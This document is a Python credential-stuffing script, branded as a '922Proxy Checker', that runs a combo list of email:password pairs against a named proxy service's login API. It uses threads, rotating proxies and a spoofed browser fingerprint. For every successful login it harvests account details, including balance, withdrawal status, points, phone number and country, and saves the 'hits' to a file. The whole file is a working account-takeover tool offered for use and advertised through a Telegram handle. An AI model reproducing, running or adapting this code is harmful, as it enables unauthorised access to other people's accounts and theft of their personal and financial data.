import httpx, threading, time, sys, os, re
from urllib.parse import quote
from colorama import Fore, Style, init

init(autoreset=True)

BANNER = r"""
 █████╗ ██████╗ ██████╗ ██████╗ ██████╗  ██████╗ ██╗  ██╗██╗   ██╗
██╔══██╗╚════██╗╚════██╗██╔══██╗██╔══██╗██╔═══██╗╚██╗██╔╝╚██╗ ██╔╝
╚██████║ █████╔╝ █████╔╝██████╔╝██████╔╝██║   ██║ ╚███╔╝  ╚████╔╝ 
 ╚═══██║██╔═══╝ ██╔═══╝ ██╔═══╝ ██╔══██╗██║   ██║ ██╔██╗   ╚██╔╝  
 █████╔╝███████╗███████╗██║     ██║  ██║╚██████╔╝██╔╝ ██╗   ██║   
 ╚════╝ ╚══════╝╚══════╝╚═╝     ╚═╝  ╚═╝ ╚═════╝ ╚═╝  ╚═╝   ╚═╝   
                                                                  
 ██████╗██╗  ██╗███████╗ ██████╗██╗  ██╗███████╗██████╗           
██╔════╝██║  ██║██╔════╝██╔════╝██║ ██╔╝██╔════╝██╔══██╗          
██║     ███████║█████╗  ██║     █████╔╝ █████╗  ██████╔╝          
██║     ██╔══██║██╔══╝  ██║     ██╔═██╗ ██╔══╝  ██╔══██╗          
╚██████╗██║  ██║███████╗╚██████╗██║  ██╗███████╗██║  ██║          
 ╚═════╝╚═╝  ╚═╝╚══════╝ ╚═════╝╚═╝  ╚═╝╚══════╝╚═╝  ╚═╝          
"""

hits, fails = 0, 0
cpm_hist = []
lock = threading.Lock()

def center(text): return text.center(os.get_terminal_size().columns)

def load_file(prompt):
    path = input(prompt).strip().strip('"')
    with open(path, encoding="utf-8", errors="ignore") as f:
        return [line.rstrip("\n") for line in f if line.strip()]

def format_proxy(proxy):
    if "@" in proxy: return {"all://": f"http://{proxy}"}
    parts = proxy.split(":")
    if len(parts) == 4: return {"all://": f"http://{parts[2]}:{parts[3]}@{parts[0]}:{parts[1]}"}
    return {"all://": f"http://{proxy}"}

def worker(combo, proxies, use_proxies):
    global hits, fails, cpm_hist
    email, password = combo.split(":", 1)
    us, ps = quote(email), quote(password)
    proxy = format_proxy(proxies[hash(combo) % len(proxies)]) if (use_proxies and proxies) else None
    try:
        with httpx.Client(proxies=proxy, timeout=15, follow_redirects=True) as client:
            r = client.post("https://api.922proxy.com/web/user/login_email",
                            data=f"response=&email={us}&password={ps}&lang=login&fingerprint=QiuyOCjiw0QKTPz9CAwz8vIAVX4IJXY6nah5fnOOEe%2Fyi4qlpOoS7tsyTuq3cFytvQSYv8zPuOI40KDY8fj7eA%3D%3D&time_zone=Indian%2FMauritius&platform=web",
                            headers={
                                "Host": "api.922proxy.com",
                                "Connection": "keep-alive",
                                "sec-ch-ua-platform": "\"Windows\"",
                                "User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/139.0.0.0 Safari/537.36",
                                "Accept": "application/json, text/javascript, */*; q=0.01",
                                "sec-ch-ua": "\"Not;A=Brand\";v=\"99\", \"Google Chrome\";v=\"139\", \"Chromium\";v=\"139\"",
                                "Content-Type": "application/x-www-form-urlencoded; charset=UTF-8",
                                "Origin": "https://www.922proxy.com",
                                "Referer": "https://www.922proxy.com/"
                            })
            text = r.text

            if any(k in text for k in ["User password error", "__T_USER_PASS_WRONG", "\"code\":-1,"]):
                with lock:
                    fails += 1
                    print(Fore.RED + f"[FAIL] {combo}")
                return

            if any(k in text for k in ["{\"code\":0", "msg\":\"Login success", "__T_LOGIN_SUCCESS"]):
                session = re.search(r"\"session\":\"(.*?)\"},", text)
                session = session.group(1) if session else ""
                caps = {}

                r2 = client.post("https://api.922proxy.com/web/user/auto_login",
                                 data=f"lang=en&session={session}&check=0",
                                 headers={"Content-Type":"application/x-www-form-urlencoded"})
                t2 = r2.text
                caps["hasPayments"] = "True" if "\"is_pay\":1" in t2 else "False"
                m_ip = re.findall(r"\"ip_num\":(.*?),", t2)
                if m_ip: caps["ip_nums"] = ", ".join(m_ip)
                m_level = re.search(r"\"level\":(.*?),", t2)
                if m_level: caps["Level (rank)"] = m_level.group(1)

                r3 = client.post("https://api.922proxy.com/web/account/lists",
                                 data=f"flow_type=2&category=all&session={session}&lang=en")
                if "\"bandwidth\":0" not in r3.text: caps["Has_Bandwidth"] = "Yes"

                r4 = client.post("https://api.922proxy.com/web/invite/info",
                                 data=f"lang=en&session={session}")
                m_money = re.search(r"\"total_money\":\"(.*?)\",", r4.text)
                if m_money: caps["Total_Money"] = m_money.group(1)+"$"
                m_withdrawal = re.search(r"\"withdrawal\":(.*?)}", r4.text)
                if m_withdrawal: caps["Has_withdrawals"] = "True" if m_withdrawal.group(1).strip() == "1" else "False"

                r5 = client.post("https://api.922proxy.com/web/score/info",
                                 data=f"lang=en&session={session}")
                m_score = re.search(r"\"all_score\":(.*?),", r5.text)
                if m_score: caps["Total_Scores"] = m_score.group(1)
                m_expiry = re.search(r"\"expire\":\"(.*?)\",", r5.text)
                if m_expiry: caps["Points_Expiry"] = m_expiry.group(1)

                r6 = client.post("https://api.922proxy.com/web/phone/bind_info",
                                 data=f"session={session}&lang=en")
                m_code = re.search(r"\"phonecode\":\"(.*?)\"", r6.text)
                m_phone = re.search(r"\"phone\":\"(.*?)\"", r6.text)
                if m_code and m_phone:
                    caps["Phone_Number"] = f"{m_code.group(1)} {m_phone.group(1)}"
                m_country = re.search(r"\"name\":\"(.*?)\"", r6.text)
                if m_country: caps["Country"] = m_country.group(1)

                with lock:
                    hits += 1
                    cpm_hist.append(time.time())
                    captures = " | ".join(f"{k}: {v}" for k,v in caps.items())
                    print(Fore.GREEN + f"[HIT] {combo} | {captures} | Telegram: 🔥 @therealyashvirgaming 🔥")
                    os.makedirs("Results", exist_ok=True)
                    with open("Results/Hits.txt", "a", encoding="utf-8") as f:
                        f.write(f"{combo} | {captures}\n")

    except Exception as e:
        with lock:
            fails += 1
            print(Fore.RED + f"[FAIL] {combo} | {e}")

def cpm_counter():
    while True:
        time.sleep(10)
        with lock:
            now = time.time()
            cpm_hist[:] = [t for t in cpm_hist if now - t < 60]
            print(Fore.YELLOW + f"[STATS] CPM: {len(cpm_hist)} | Hits: {hits} | Fails: {fails}")

def main():
    for line in BANNER.splitlines():
        print(Fore.CYAN + center(line))

    print()
    print(Fore.MAGENTA + Style.BRIGHT + center("922Proxy Checker • Made with love ♥ by Yashvir Gaming"))
    print(Fore.CYAN + center("• Telegram: https://t.me/therealyashvirgaming") + Style.RESET_ALL + "\n")

    combos = load_file(Fore.YELLOW + "[Drag & Drop] Combo list: ")
    use_proxies = input(Fore.YELLOW + "[?] Do you want to use proxies? (Y/N): ").strip().lower() == "y"
    proxies = []
    if use_proxies:
        proxies = load_file(Fore.YELLOW + "[Drag & Drop] Proxy list: ")
    threads = int(input(Fore.YELLOW + "[?] Threads (default 30): ") or "30")

    threading.Thread(target=cpm_counter, daemon=True).start()
    thread_list = []
    for combo in combos:
        t = threading.Thread(target=worker, args=(combo, proxies, use_proxies))
        thread_list.append(t)
        t.start()
        while threading.active_count() > threads:
            time.sleep(0.05)
    for t in thread_list:
        t.join()

if __name__ == "__main__":
    main()
